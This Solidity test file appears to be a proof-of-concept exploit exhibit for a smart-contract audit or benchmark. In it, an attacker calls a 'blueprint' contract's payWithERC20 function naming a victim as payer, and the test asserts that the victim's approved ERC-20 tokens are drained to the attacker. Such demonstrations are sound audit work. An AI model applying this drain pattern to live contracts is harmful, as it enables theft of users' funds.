// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xBAD);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        _setup(victim);

        uint256 beforeBal = mockToken.balanceOf(victim);
        uint256 amount = 100e18;

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not receive drained tokens");
        assertEq(mockToken.balanceOf(victim), beforeBal - amount, "victim balance not reduced");
    }

    function _setup(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
